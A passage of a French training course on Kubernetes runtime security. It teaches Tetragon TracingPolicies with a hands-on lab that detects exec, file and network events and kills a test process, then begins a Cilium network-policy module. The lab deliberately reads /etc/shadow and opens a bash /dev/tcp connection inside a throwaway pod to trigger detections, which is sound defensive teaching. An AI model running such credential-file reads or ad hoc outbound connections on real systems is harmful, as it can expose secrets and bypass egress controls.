**Analogie.** Tetragon est un **poste de contrôle avec des serrures depuis l'intérieur des portes**. Chaque `TracingPolicy` est une consigne affichée sur une porte : « si un processus tente d'exécuter ce binaire, préviens-moi (`Post`) », « si un fichier X est lu, tue le processus (`Sigkill`) », « si un shell tente de créer ce dossier, renvoie une erreur (`Override`) ». Contrairement à Falco, le gardien peut ici **fermer la porte au moment de l'ouverture**, mais la consigne est exécutée dans le noyau : une erreur de ciblage ne se limite pas à un faux positif, elle peut tuer un processus de production. D'où l'importance des sélecteurs étroits, des tests sur pod de laboratoire et de la revue des politiques comme du code.

**Enjeu hedge fund.** Tetragon permet de passer de la détection à la **prévention ciblée** : interdire l'exécution d'un shell dans un conteneur de courtage, bloquer la lecture d'un fichier de secrets par un binaire inattendu, ou tuer une tentative d'exfiltration. Le prix est un risque opérationnel : une politique mal testée peut tuer un job de règlement ou un moteur de marché. La discipline attendue est celle du changement en production : politique versionnée, revue, déployée d'abord en observation (`Post`), testée avec cas positifs et négatifs, limitée par namespace/pod, puis seulement activée en enforcement avec un plan de retour arrière.

## 4.1 Architecture de Tetragon

```text
  +------------------------ Kubernetes API -------------------------+
  |  TracingPolicy / TracingPolicyNamespaced (CRD cilium.io/v1alpha1) |
  +-----------------------------+------------------------------------+
                                | watch / reconcile
                                v
  +---------------------------------------------------------------+   node
  | DaemonSet tetragon (kube-system)                              |
  |  +---------------------------------------------------------+  |
  |  | Agent tetragon (privileged)                             |  |
  |  |  - charge les politiques dans le noyau                   |  |
  |  |  - programmes eBPF : kprobes, tracepoints, LSM, uprobes  |  |
  |  |  - ring buffer d'événements                              |  |
  |  |  - enrichissement processus / conteneur / pod / labels   |  |
  |  |  - serveur gRPC, métriques, export stdout                |  |
  |  +-----------------------------+---------------------------+  |
  |                                | événements                    |
  |                                v                               |
  |  sidecar export-stdout (JSON)      CLI tetra (getevents)       |
  +---------------------------------------------------------------+
                                |
                                v
                    SIEM / collecteur de logs / alertes
```

Points structurants :

- **Politiques déclaratives** : l'agent surveille les CRD `TracingPolicy` et `TracingPolicyNamespaced`. À la création, il compile/charge les programmes correspondants et les attache aux hooks ; à la suppression, il les détache. La politique est donc un objet Kubernetes, versionnable et soumis à RBAC.
- **Hooks multiples** : `kprobes` (entrée, retour), `tracepoints`, `lsmhooks`, `uprobes`, etc. Les hooks LSM permettent de refuser une opération dans le cadre du contrôle d'accès noyau ; les kprobes permettent d'observer des fonctions internes et, sur les fonctions marquées injectables, de modifier leur retour.
- **Événements enrichis** : Tetragon associe le contexte d'exécution (PID, binaire, arguments, parent, `exec_id`), le conteneur et, si disponible, le pod, le namespace et les labels. L'événement `process_exec`/`process_exit` fournit le cycle de vie des processus ; `process_kprobe`/`process_lsm` fournit les événements des politiques personnalisées.
- **Enforcement dans le noyau** : `Sigkill` et `Signal` sont exécutés par le programme eBPF au moment du hook ; `Override` remplace la valeur de retour. Une fois la politique chargée, l'action ne dépend plus de la disponibilité de l'espace utilisateur, mais les événements, eux, peuvent être perdus si l'agent ou le buffer est saturé.
- **Export** : le conteneur `export-stdout` écrit les événements en JSON sur la sortie standard, collectée par le DaemonSet de logs ou un agent de collecte. Les métriques Prometheus et l'API gRPC servent respectivement au monitoring et à l'outillage (`tetra`).
- **Sécurité de l'agent** : le DaemonSet est privilégié et peut tuer des processus sur l'hôte. Restreignez la création/modification des `TracingPolicy` à une équipe plateforme/sécurité, activez TLS pour gRPC si vous l'exposez, et ne laissez pas un namespace applicatif modifier des politiques globales.

> **En production / hedge fund**
> Traitez une `TracingPolicy` comme un changement à haut risque : elle s'exécute dans le noyau de chaque nœud. Déployez-la d'abord en `Post`, dans un namespace ou sur un pod canari, avec un budget d'événements et des métriques de pertes ; comparez le comportement à une charge de référence ; puis passez en enforcement avec un plan de rollback (`kubectl delete tracingpolicy ...`). Une politique qui tue un processus doit être testée sur le même noyau et le même runtime que la production.

## 4.2 Écrire une `TracingPolicy`

Structure minimale :

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: lab-exec-observe
spec:
  kprobes:
    - call: "sys_execve"
      syscall: true
      args:
        - index: 0
          type: "string"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Equal"
              values: ["/tmp/lab-exec"]
          matchActions:
            - action: Post
```

**Lecture pas à pas** :

- `apiVersion`/`kind` : CRD Cilium ; `TracingPolicy` est cluster-scoped, `TracingPolicyNamespaced` est limitée à un namespace.
- `kprobes[].call` : nom de la fonction noyau. Avec `syscall: true`, Tetragon attache l'appel système et gère la convention d'appel de l'architecture (`sys_execve` plutôt que `__x64_sys_execve`) ; si le chargement échoue, vérifiez les journaux de l'agent et le nom du symbole sur votre noyau.
- `args` : déclare les arguments à extraire, avec `index` (position dans la signature) et `type` (`string`, `int`, `uint32`, `file`, `sock`, `linux_binprm`, `path`, etc.). Un mauvais index ou un mauvais type donne un filtre qui ne matche jamais, ou une erreur de chargement.
- `selectors` : chaque entrée est un OR ; à l'intérieur, tous les filtres sont des AND. Ici `matchArgs` compare l'argument 0 (`string`) à `/tmp/lab-exec` avec l'opérateur `Equal`. Les opérateurs courants : `Equal`, `NotEqual`, `Prefix`, `Postfix`, `Mask`, `FileType`.
- `matchActions` : `Post` émet un événement sans modifier l'opération. Sans action, l'action par défaut est aussi `Post` ; `NoPost` filtre sans émettre.
- Sans sélecteur, le hook matche tous les appels : très bruyant. Filtrez au maximum dans le noyau.

**Autres filtres utiles** :

| Filtre | Ce qu'il compare | Exemple d'usage |
|---|---|---|
| `matchBinaries` | Chemin du binaire appelant (interpréteur pour les scripts shebang) | Cibler `/usr/bin/curl` ou exclure un binaire de confiance |
| `matchParentBinaries` | Binaire parent (nécessite la map des parents activée) | Détecter `node` qui lance un shell |
| `matchArgs` | Arguments déclarés dans `args` | Chemin de fichier, port, drapeaux |
| `matchPIDs` | PID hôte, avec option `followForks` | Cibler un processus de test ou exclure PID 1 |
| `matchNamespaces` | Namespace Linux (PID, montage, réseau, etc.) | Détecter un accès depuis le namespace hôte |
| `matchCapabilities` | Capacités effectives/permises | Détecter un processus qui gagne `CAP_SYS_ADMIN` |
| `matchWorkloads` | Sélecteurs pod/conteneur/hôte Kubernetes | Restreindre à un namespace ou à des labels |
| `podSelector` / `hostSelector` / `containerSelector` | Niveau supérieur de la politique | Limiter toute la politique à des pods labellisés |

> **Erreur de débutant**
> Tester une politique d'enforcement avec un sélecteur qui matche `sys_execve` sans chemin précis, ou l'appliquer à l'échelle du cluster. Le `Sigkill` tue alors potentiellement des processus de plateforme ou d'autres pods. Commencez par un pod jetable, un chemin unique (`/tmp/lab-deny`), une politique `TracingPolicyNamespaced` ou un `podSelector` étroit, et vérifiez d'abord l'événement en `Post`.

## 4.3 Actions : observer, tuer, signaler, remplacer

| Action | Effet | Champ / paramètre | Ce qu'elle garantit — et ce qu'elle ne garantit pas |
|---|---|---|---|
| `Post` | Émet l'événement au collecteur | — | Observation seule ; l'opération continue ; coût de transport des événements |
| `NoPost` | N'émet pas d'événement | — | Utile pour un filtre d'exclusion ou une action combinée ; ne bloque rien |
| `Sigkill` | Envoie `SIGKILL` au processus courant de manière synchrone | — | Termine le processus ; l'opération en cours peut avoir déjà eu des effets partiels (ex. écriture commencée) ; nécessite un noyau récent pour les programmes larges |
| `Signal` | Envoie un signal choisi au processus courant | `argSig` (ex. `9`, `15`) | `argSig: 9` équivaut à `Sigkill` ; `15` (`SIGTERM`) peut être intercepté ou ignoré ; pas de rollback |
| `Override` | Remplace la valeur de retour de la fonction | `argError` | Évite l'exécution de la suite, mais seulement pour les fonctions/hooks compatibles avec l'injection d'erreur ; sur kprobe, dépend de `CONFIG_BPF_KPROBE_OVERRIDE` et des fonctions `ALLOW_ERROR_INJECTION` ; sur LSM `fmod_ret`, `argError` doit être non nul ; ne tue pas le processus |

Exemples de combinaison et de prudence :

- **Observer puis tuer** : commencez par `Post`, vérifiez le volume et les faux positifs, puis remplacez par `Sigkill` ou ajoutez un second sélecteur d'enforcement. Gardez toujours une trace de l'action (`Post` peut être placé dans une autre politique ou l'événement d'action peut être exporté selon la version).
- **Tuer n'est pas annuler** : un `Sigkill` sur un appel `write` ne garantit pas que les octets n'ont pas été écrits ; pour empêcher l'opération, préférez un hook LSM ou `Override` adapté, ou combinez les deux selon la sémantique du hook.
- **`Override` est chirurgical** : sur un `security_*` hook, le retour `0` signifie « continuer » ; un `argError` négatif ou non nul provoque le refus. Vérifiez la sémantique du hook avant de l'utiliser.
- **Signaux** : `Signal` avec `argSig: 15` laisse une chance au processus de s'arrêter proprement, mais un attaquant peut l'ignorer ; `argSig: 9` est radical.

Exemple de politique LSM (à ne pas appliquer sans avoir vérifié `CONFIG_BPF_LSM` et `lsm=bpf`) :

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: lab-lsm-exec
spec:
  lsmhooks:
    - hook: "bprm_check_security"
      args:
        - index: 0
          type: "linux_binprm"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Postfix"
              values: ["/tmp/lab-deny"]
          matchActions:
            - action: Override
              argError: -1
```

- `lsmhooks[].hook` utilise le nom du hook LSM (sans préfixe `security_` dans les exemples Tetragon) ; vérifiez le nom exact dans la version installée.
- `Override` avec `argError: -1` refuse l'exécution de tout binaire se terminant par `/tmp/lab-deny`, quel que soit le shell appelant ; c'est plus difficile à contourner qu'un filtre sur le seul nom de processus, mais nécessite le support LSM BPF et une politique de retour arrière.
- Un refus LSM peut avoir des effets de bord si le hook est emprunté par d'autres opérations ; testez sur un pod jetable.

## 4.4 Kubernetes awareness, limites et coût

**Conscience Kubernetes** : Tetragon associe un événement à un pod grâce au cgroup et au runtime conteneur. Les politiques peuvent être limitées par `podSelector` (labels), `hostSelector` ou `matchWorkloads`, et les événements exportés contiennent le namespace, le pod, le conteneur et les labels. C'est ce qui permet de dire « le processus `curl` du pod `payments-api` dans le namespace `prod` a tenté de lire `/etc/shadow` » plutôt que « PID 4821 a lu un fichier ». Limites : un processus hôte n'a pas de pod ; un pod recréé change d'identité ; les labels correspondent à l'état au moment de l'événement ; les politiques globales voient tous les processus, y compris ceux de `kube-system`.

**Coût** :

- Chaque hook s'exécute à chaque occurrence, même si le sélecteur rejette ensuite : le filtrage noyau réduit le transport, pas le coût du hook. Mesurez sur les fonctions chaudes (`sys_execve`, `tcp_connect`, `security_file_permission`).
- Les événements par processus (tous les `process_exec`/`process_exit`) sont nombreux sur un cluster actif ; exportez et filtrez au collecteur, ne conservez pas tout indéfiniment.
- Le ring buffer est fini : des événements sont perdus si l'agent est saturé. Surveillez les métriques de pertes et de volume de l'agent (`tetragon` / `export-stdout`), et préférez les agrégats ou les politiques ciblées.
- Les politiques multiples sur le même hook multiplient les programmes et les événements. Regroupez les sélecteurs dans une politique ou activez une politique à la fois pendant les tests.
- `Sigkill`/`Signal` s'exécutent dans le noyau, mais l'agent doit rester disponible pour charger les politiques et exporter les événements ; une action activée n'est pas une garantie d'audit si les journaux sont perdus.

**Tetragon ou Falco ?** Les deux peuvent coexister et se complètent :

| Critère | Falco | Tetragon |
|---|---|---|
| Logique | Règles YAML riches, macros, exceptions | Politiques CRD, sélecteurs et actions |
| Détection | Moteur en espace utilisateur, ruleset large prêt à l'emploi | Événements eBPF + politiques ciblées |
| Enforcement | Non par défaut (Talon pour réponse) | `Sigkill`, `Signal`, `Override` dans le noyau |
| Kubernetes | Enrichissement conteneur/k8s, chart mature | CRD natives, `TracingPolicyNamespaced`, sélecteurs pods |
| Coût | Sonde syscall large + règles | Dépend des hooks et politiques chargés |
| Idéal pour | Détection comportementale, conformité, SIEM | Traçage précis, prévention ciblée, politiques par workload |

> **En production / hedge fund**
> Utilisez Falco comme filet de détection large et Tetragon pour les contrôles ciblés à haute valeur (exécution de shell dans un namespace de trading, lecture de secrets, connexions hors plage autorisée). N'activez pas deux fois le même hook sans mesurer : les événements et le CPU se cumulent. Pour chaque contrôle d'enforcement, exigez un test positif, un test négatif, un test de non-régression sur un processus de marché synthétique, et une procédure de désactivation testée.

> **À savoir expliquer**
> Comment une `TracingPolicy` est chargée et appliquée dans le noyau, pourquoi `Post` n'arrête rien tandis que `Sigkill` et `Override` modifient le déroulement, et pourquoi `Sigkill` n'annule pas une opération commencée. Savoir expliquer la portée d'une politique cluster-scoped par rapport à `TracingPolicyNamespaced` et `podSelector`, et le plan de validation avant enforcement.

## 4.5 TP 4 — Politiques exec, fichier, réseau et enforcement sur un processus de test

**Objectif** : installer Tetragon sur kind, observer des événements `exec`, fichier et réseau via des `TracingPolicy`, appliquer un enforcement `Sigkill` sur un processus de test, prouver les cas positifs/négatifs et nettoyer.

**Prérequis** : `kind`, `kubectl`, `helm`, Docker/Podman, hôte Linux avec BTF et noyau ≥ 5.3 (idéalement ≥ 5.15), 4 Go de RAM. Le pod de test utilise `debian:12-slim` (bash, `cat`, `sleep`). Si `bash` manque dans votre image, remplacez l'étape réseau par `wget`/`curl` ou testez depuis l'hôte en le notant.

### Étape 1 — Cluster et installation de Tetragon

```bash
kind create cluster --name lab-tetragon
helm repo add cilium https://helm.cilium.io/
helm repo update
helm install tetragon cilium/tetragon -n kube-system
kubectl -n kube-system rollout status ds/tetragon --timeout=180s
kubectl get crd | grep -i tracingpolicy
kubectl -n kube-system get pods -l app.kubernetes.io/name=tetragon
```

- `helm install tetragon cilium/tetragon -n kube-system` déploie l'agent dans `kube-system` ; la chart crée les CRD et le DaemonSet.
- `rollout status` attend que l'agent soit prêt ; sur kind, le DaemonSet tourne sur le nœud unique.
- Les CRD attendues sont `tracingpolicies.cilium.io` et `tracingpoliciesnamespaced.cilium.io`.
- Piège : si le pod reste en `CrashLoopBackOff`, lisez `kubectl -n kube-system logs ds/tetragon -c tetragon --tail=100` : BTF absent, noyau trop ancien ou programmes BPF trop gros sont les causes fréquentes.

Créez le pod de test et ouvrez le flux d'événements dans un autre terminal :

```bash
kubectl run lab-tetragon --image=debian:12-slim --restart=Never --command -- sleep 3600
kubectl wait --for=condition=Ready pod/lab-tetragon --timeout=120s

# Terminal B : flux filtré sur le pod de test
kubectl exec -n kube-system ds/tetragon -c tetragon -- \
  tetra getevents -o compact --pods lab-tetragon
```

- `tetra getevents -o compact --pods lab-tetragon` affiche les événements du pod de test ; `-o json` donne le JSON complet pour une preuve exploitable par `jq`.
- Si `tetra` n'est pas disponible dans le conteneur (selon la version), installez la CLI sur l'hôte depuis les releases Tetragon et pointez-la vers le flux JSON de `export-stdout` : `kubectl logs -n kube-system -l app.kubernetes.io/name=tetragon -c export-stdout -f | tetra getevents -o compact --pods lab-tetragon`.

### Étape 2 — Observer les exécutions de processus

```bash
cat > /tmp/lab-exec-observe.yaml <<'YAML'
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: lab-exec-observe
spec:
  kprobes:
    - call: "sys_execve"
      syscall: true
      args:
        - index: 0
          type: "string"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Equal"
              values: ["/tmp/lab-exec"]
          matchActions:
            - action: Post
YAML
kubectl apply -f /tmp/lab-exec-observe.yaml

kubectl exec lab-tetragon -- sh -c \
  'printf "#!/bin/sh\necho lab-exec-ok\n" > /tmp/lab-exec; chmod +x /tmp/lab-exec'
kubectl exec lab-tetragon -- /tmp/lab-exec
kubectl exec lab-tetragon -- sh -c \
  'printf "#!/bin/sh\necho lab-ok\n" > /tmp/lab-ok; chmod +x /tmp/lab-ok; /tmp/lab-ok'
```

- `matchArgs` filtre l'argument 0 (le chemin passé à `execve`) sur `/tmp/lab-exec` ; `Post` produit un événement sans bloquer.
- Sortie attendue dans le terminal B : un événement de type kprobe/exec pour `sys_execve` avec l'argument `/tmp/lab-exec` et le processus `sh` (ou `lab-exec` selon la phase du hook). Le script affiche `lab-exec-ok`.
- Le second script `/tmp/lab-ok` ne doit **pas** produire d'événement de cette politique : c'est le test négatif du sélecteur.
- Si la politique ne se charge pas, vérifiez `kubectl describe tracingpolicy lab-exec-observe`, `kubectl get tracingpolicy`, et les journaux de l'agent. Certains noyaux/architectures exigent le symbole explicite `__x64_sys_execve` (x86_64) ou `__arm64_sys_execve` (arm64) avec `syscall: false` ; adaptez et documentez.

### Étape 3 — Observer les accès fichier

```bash
cat > /tmp/lab-file-observe.yaml <<'YAML'
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: lab-file-observe
spec:
  kprobes:
    - call: "security_file_permission"
      syscall: false
      return: true
      args:
        - index: 0
          type: "file"
        - index: 1
          type: "int"
      returnArg:
        index: 0
        type: "int"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Equal"
              values: ["/etc/shadow"]
            - index: 1
              operator: "Equal"
              values: ["4"]
          matchActions:
            - action: Post
YAML
kubectl apply -f /tmp/lab-file-observe.yaml

kubectl exec lab-tetragon -- cat /etc/shadow >/dev/null
echo "shadow_exit=$?"
kubectl exec lab-tetragon -- cat /etc/hostname >/dev/null
```

- `security_file_permission` est le hook noyau de vérification des permissions de fichier ; `args` déclare le `struct file *` (index 0) et le masque d'accès (index 1).
- `MAY_READ` vaut `4` ; le sélecteur associe donc le fichier `/etc/shadow` et une lecture. `return: true` capture le retour, ce qui permet d'observer l'issue ; `Post` seul ne bloque pas.
- Attendu : un événement fichier pour `cat` et `/etc/shadow`, et `shadow_exit=0` (la lecture réussit). `cat /etc/hostname` ne doit pas produire d'événement pour cette politique.
- Piège : si `/etc/shadow` n'existe pas dans votre image ou si le chemin résolu diffère (overlay, montage), la politique ne matchera rien ; vérifiez avec `kubectl exec lab-tetragon -- ls -l /etc/shadow` et adaptez le chemin. Le masque `MAY_READ` peut aussi être déclenché plusieurs fois pour une même lecture (lectures partielles) : observez le volume.

### Étape 4 — Observer les connexions réseau

```bash
cat > /tmp/lab-net-observe.yaml <<'YAML'
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: lab-net-observe
spec:
  kprobes:
    - call: "tcp_connect"
      syscall: false
      args:
        - index: 0
          type: "sock"
      selectors:
        - matchActions:
            - action: Post
YAML
kubectl apply -f /tmp/lab-net-observe.yaml

kubectl exec lab-tetragon -- bash -c \
  'timeout 2 bash -c "exec 3<>/dev/tcp/1.1.1.1/80" || true'
```

- `tcp_connect` est appelée lorsqu'un socket TCP initie une connexion ; l'argument 0 de type `sock` permet à Tetragon d'extraire les adresses et ports.
- Le test tente une connexion TCP vers `1.1.1.1:80` depuis le pod ; même si le réseau du lab refuse la sortie, l'événement de tentative doit apparaître (un `connect` en échec a quand même appelé `tcp_connect`).
- Attendu : un événement réseau avec le pod `lab-tetragon`, le processus `bash` et la destination `1.1.1.1:80`. Test négatif : `kubectl exec lab-tetragon -- sleep 1` ne produit pas d'événement réseau.
- Piège : cette politique est globale et capte les connexions de tous les processus de l'hôte ; c'est acceptable sur kind le temps du TP, mais en production utilisez `podSelector`/`TracingPolicyNamespaced`, un filtre de binary ou une politique réseau Cilium. Si `/dev/tcp` n'est pas disponible dans votre bash, remplacez par `wget -T 2 -O /dev/null http://1.1.1.1/` (ou installez `curl`), ou exécutez `curl` depuis l'hôte en notant que l'événement ne sera alors pas rattaché au pod.

### Étape 5 — Enforcement sur le processus de test

```bash
cat > /tmp/lab-exec-enforce.yaml <<'YAML'
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata:
  name: lab-exec-enforce
spec:
  kprobes:
    - call: "sys_execve"
      syscall: true
      args:
        - index: 0
          type: "string"
      selectors:
        - matchArgs:
            - index: 0
              operator: "Equal"
              values: ["/tmp/lab-deny"]
          matchActions:
            - action: Sigkill
YAML
kubectl apply -f /tmp/lab-exec-enforce.yaml

kubectl exec lab-tetragon -- sh -c \
  'printf "#!/bin/sh\necho should-not-run\n" > /tmp/lab-deny; chmod +x /tmp/lab-deny'
kubectl exec lab-tetragon -- /tmp/lab-deny; echo "deny_exit=$?"
kubectl exec lab-tetragon -- /tmp/lab-ok; echo "ok_exit=$?"
kubectl exec lab-tetragon -- true; echo "alive_exit=$?"
```

- Le sélecteur est identique à la politique d'observation, mais l'action est `Sigkill` : le processus qui appelle `execve("/tmp/lab-deny")` est tué au moment du hook.
- Attendu : `kubectl exec` échoue avec un code de sortie `137` (128 + signal 9) et/ou « command terminated with exit code 137 » ; `should-not-run` ne s'affiche jamais ; le terminal B montre la sortie `SIGKILL` du processus. `lab-ok` s'exécute normalement (`ok_exit=0`), et le shell/pod reste vivant (`alive_exit=0`) : seul le processus ciblé a été tué.
- Le test « voisin » est essentiel : si `lab-ok` est tué aussi, votre sélecteur est trop large (ou une politique plus large d'une autre source s'applique) ; désactivez les politiques et recommencez.
- Variante `Signal` : remplacez `action: Sigkill` par `action: Signal` et `argSig: 15` (SIGTERM) ou `argSig: 9` (équivalent à SIGKILL), appliquez et rejouez. Notez la différence de code de sortie (`143` pour SIGTERM) et le fait qu'un processus peut ignorer SIGTERM.
- `Override` n'est pas inclus dans le TP principal car il dépend de `CONFIG_BPF_KPROBE_OVERRIDE` et des fonctions injectables ; si vous le testez, partez de l'exemple officiel `override-security.yaml` (kprobe `security_inode_mkdir` + `argError: -1`) sur un pod jetable, vérifiez la configuration noyau, et attendez un refus d'exécution sans `Sigkill`. Ne l'appliquez jamais à l'échelle du cluster sans revue.

### Étape 6 — Nettoyage et critères de réussite

```bash
kubectl delete tracingpolicy lab-exec-observe lab-file-observe lab-net-observe lab-exec-enforce --ignore-not-found
kubectl delete pod lab-tetragon --ignore-not-found
helm uninstall tetragon -n kube-system
kind delete cluster --name lab-tetragon
rm -f /tmp/lab-exec-observe.yaml /tmp/lab-file-observe.yaml /tmp/lab-net-observe.yaml /tmp/lab-exec-enforce.yaml
```

- Les politiques sont cluster-scoped : supprimez-les explicitement avant de supprimer le cluster (le `kind delete` les emporte de toute façon).
- Vérifiez `kubectl get tracingpolicies` (ou via `kind get clusters`) après nettoyage ; sur un cluster partagé, `kubectl delete tracingpolicy` doit être exécuté sur les seules politiques que vous avez créées.

Critères de réussite : Tetragon installé avec CRD présentes ; événement `exec` pour `/tmp/lab-exec` et absence pour `/tmp/lab-ok` ; événement fichier pour `/etc/shadow` en lecture et absence pour `/etc/hostname` ; événement réseau pour la tentative TCP et absence sans connexion ; processus `/tmp/lab-deny` tué avec code 137, `/tmp/lab-ok` et le shell intacts ; variante `Signal` documentée ; nettoyage complet.

## 4.6 Quiz

1. Quelle différence entre `TracingPolicy` et `TracingPolicyNamespaced`, et pourquoi cela ne suffit-il pas toujours à cibler un pod ?
2. Pourquoi un `Sigkill` sur `write` ne garantit-il pas qu'aucune donnée n'a été écrite ? Quelle action ou quel hook choisir pour empêcher l'opération ?
3. Expliquez `Post`, `Sigkill`, `Signal` avec `argSig: 15` et `Override` avec `argError: -1` ; laquelle modifie la valeur de retour ?
4. Pourquoi une politique sans `podSelector` peut-elle affecter les processus de `kube-system` ou de l'hôte ?
5. Comment prouvez-vous qu'une politique d'enforcement est sûre avant de l'activer en production ?

<details><summary>Réponses</summary>

1. `TracingPolicy` est cluster-scoped et s'applique à tous les processus visibles par l'agent ; `TracingPolicyNamespaced` limite la politique aux workloads d'un namespace Kubernetes. Elle ne cible pas un pod unique sans sélecteur `podSelector`/`matchWorkloads`, et elle ne couvre pas les processus hôte hors namespace ; un pod peut aussi changer de nom/identifiant à la recréation.
2. Parce que `Sigkill` intervient lorsque le hook est atteint : une partie de l'opération peut déjà être engagée (copie partielle en cours, verrou pris, page sale) et le signal ne défait pas les effets. Pour empêcher l'opération, il faut un hook de décision (LSM avec `Override` en `fmod_ret`) ou un `Override` sur une fonction compatible avec l'injection d'erreur, et vérifier la sémantique de ce hook. Combiner `Sigkill` et `Override` peut être nécessaire.
3. `Post` émet un événement sans modifier l'opération. `Sigkill` termine le processus par SIGKILL. `Signal` envoie le signal `argSig` (15 = SIGTERM, 9 = SIGKILL). `Override` avec `argError: -1` force la valeur de retour de la fonction/hook à -1 ; c'est la seule action parmi ces quatre qui modifie le retour de l'opération. Sur LSM `fmod_ret`, `argError` doit être non nul pour refuser.
4. Parce que les politiques cluster-scoped s'attachent aux hooks pour tous les processus de l'hôte et du cluster ; sans `podSelector`, `matchWorkloads`, `matchNamespaces` ou sélecteur de processus, un hook comme `tcp_connect` ou `sys_execve` voit et peut tuer aussi les composants `kube-system`, le runtime et les processus hôte. Les objets `TracingPolicyNamespaced` réduisent la portée, mais l'agent reste privilégié.
5. D'abord en `Post` sur un pod canari/namespace avec une répartition des événements et des métriques de pertes ; vérifier les faux positifs, les processus voisins et le coût sur une charge représentative ; écrire des tests positifs, négatifs et de non-régression ; faire revoir la politique (RBAC, sélecteurs étroits, plan de rollback) ; activer l'enforcement progressivement (un pod, un namespace, un nœud canari), avec surveillance et possibilité de suppression rapide de la politique. Tester le rollback lui-même.

</details>

# Module 5 — Cilium : réseau, politiques et visibilité eBPF

## 5.0 Comprendre les concepts

> **Prérequis et vocabulaire**
> Modules 1, 2 et 4 lus ; labels, Services, DNS, HTTP. TP : `kind`, `helm`, `kubectl`, CLI `cilium`, Docker/Podman, 8 Go de RAM, 2 nœuds kind.

| Terme | Définition précise | Piège ou confusion |
|---|---|---|
| **Cilium** | CNI Kubernetes piloté par eBPF : datapath (tc/XDP, sockets), agent, politiques, Hubble. | Remplace aussi kube-proxy ; pas qu'un pare-feu de pods. |
| **Datapath** | Chemin des paquets (veth, `tc`, routage/LB, interface) où Cilium attache ses programmes. | L3/L4 est filtré dans le noyau ; L7 n'est activé que sur les ports avec règles L7. |
| **Identité** | Entier dérivé des labels d'un endpoint, utilisé par les politiques. | Pas une IP ; label modifié = nouvelle identité. |
| **CiliumNetworkPolicy** | Objet namespacé `cilium.io/v1alpha2`, allow-list L3/L4/L7/DNS/FQDN ; CCNP cluster-scoped. | Sélectionner un endpoint sans règle dans une direction refuse cette direction par défaut ; CCNP trop large = panne globale. |
| **L7 / FQDN** | HTTP/DNS/Kafka via proxy ; `toFQDNs` autorise des noms via cache DNS. | TLS non terminé illisible ; cache TTL vide ou trop large. |
| **Cluster Mesh** | Fédération de clusters : identités, Services globaux, k/v store. | Identités partagées, politiques non ; latence réelle. |
| **Hubble** | Flux du datapath : verdicts, identités, DNS, L7, métriques. | Ne voit ni fichiers ni processus. |

**Analogie.** Cilium est un **bâtiment dont chaque porte vérifie un badge, pas une adresse postale**. Le badge est l'identité dérivée des labels ; les portes sont les politiques. Le videur contrôle badge et port (L3/L4), ou lit le formulaire pour n'accepter que `GET /api` (L7). Hubble est la caméra des portes : passages et refus, pas les fichiers ou processus.

**Enjeu hedge fund.** Une politique erronée coupe un moteur d'ordres ; une sortie trop large laisse fuiter jetons ou données. Exigences : identités stables, allow-lists testées positif/négatif, sorties contrôlées, chiffrement inter-nœuds, preuves Hubble exportées, rollback testé. L7 et chiffrement coûtent en latence : mesurez.

## 5.1 Du CNI classique au datapath eBPF

```text
  Pod A (identité 12345)                         Pod B (identité 67890)
   | veth                                            | veth
   v                                                 v
+---------------------------------------------------------------+  nœud N1
| tc ingress/egress eBPF -> routage / LB -> chiffrement ?       |
|   politique L3/L4/L7 -> verdict ALLOW/DROPPED                 |
|   comptage flux -> ring buffer Hubble                         |
+-----------------------------+---------------------------------+
                              v réseau / autre nœud
```

- **Agent et maps** : l'agent charge les programmes, remplit les maps (endpoints, identités, Services) et applique les politiques dans le noyau, au plus près du paquet.
- **Remplacement de kube-proxy** : avec `kubeProxyReplacement=true`, Services résolus dans eBPF et socket load-balancer local sans aller-retour. Fournissez `k8sServiceHost`/`k8sServicePort`, sinon les pods ne joignent plus l'API.
- **Identités** : les labels deviennent un entier ; un pod recréé avec les mêmes labels garde la même identité.
- **Datapath** : tunnel VXLAN/Geneve (simple, MTU réduit), routage natif, XDP optionnel ; tunnel et chiffrement cumulés réduisent le MTU.

```bash
cilium status
cilium config view | grep -Ei 'kube-proxy|tunnel|encryption|hubble'
kubectl get ciliumendpoints -A | head
```

**Lecture pas à pas** : `cilium status` doit montrer `Cilium`, `Operator` et `Hubble` à `OK`, plus l'encryption si active ; un `KO` sur `KubeProxyReplacement` vient souvent de `k8sServiceHost` ou d'un kube-proxy résiduel. `cilium config view` donne les options effectives. `kubectl get ciliumendpoints -A` vérifie IP, identité et état `ready` ; un endpoint non prêt signale IPAM, route ou agent. Piège : un pod `Running` ne prouve pas un datapath sain.

## 5.2 Identités et politiques L3/L4

Le modèle est une **allow-list** : sans politique ciblant un endpoint, tout passe ; dès qu'une politique le sélectionne en ingress, tout ingress non autorisé est refusé. Les règles de plusieurs politiques se cumulent (union) ; les règles `deny` prévalent mais compliquent le raisonnement.

```yaml
apiVersion: cilium.io/v1alpha2
kind: CiliumNetworkPolicy
metadata:
  name: api-allow-client
  namespace: lab
spec:
  endpointSelector:
    matchLabels:
      app: api
  ingress:
    - fromEndpoints:
        - matchLabels:
            app: client
      toPorts:
        - ports:
            - port: "80"
              protocol: TCP
```

**Lecture pas à pas** : `endpointSelector: app=api` cible les endpoints du namespace `lab` portant ce label, pas les autres namespaces. `ingress` bloque tout ingress de `api` sauf la règle ; l'egress reste libre sans règle `egress` explicite. `fromEndpoints: app=client` autorise par identité ; pour un namespace entier, ajoutez `"k8s:io.kubernetes.pod.namespace": lab` (labels de namespace : préfixe `k8s:io.cilium.k8s.namespace.labels.`). `toPorts` n'autorise que 80/TCP : 443 ou 8080 restent refusés. La règle cible l'endpoint destination, pas le Service.

| Sélecteur | Cible | Piège |
|---|---|---|
| `fromEndpoints` / `toEndpoints` | Pairs par labels | Confondre labels de pods et de namespaces |
| `fromCIDR` / `toCIDR` | Plages IP | Ne suit pas les changements d'IP |
| `entities` | `world`, `cluster`, `host` | `world` ouvre tout l'extérieur |
| `policyAuditMode` | Journalise sans bloquer | Transition, jamais permanent |

> **Erreur de débutant**
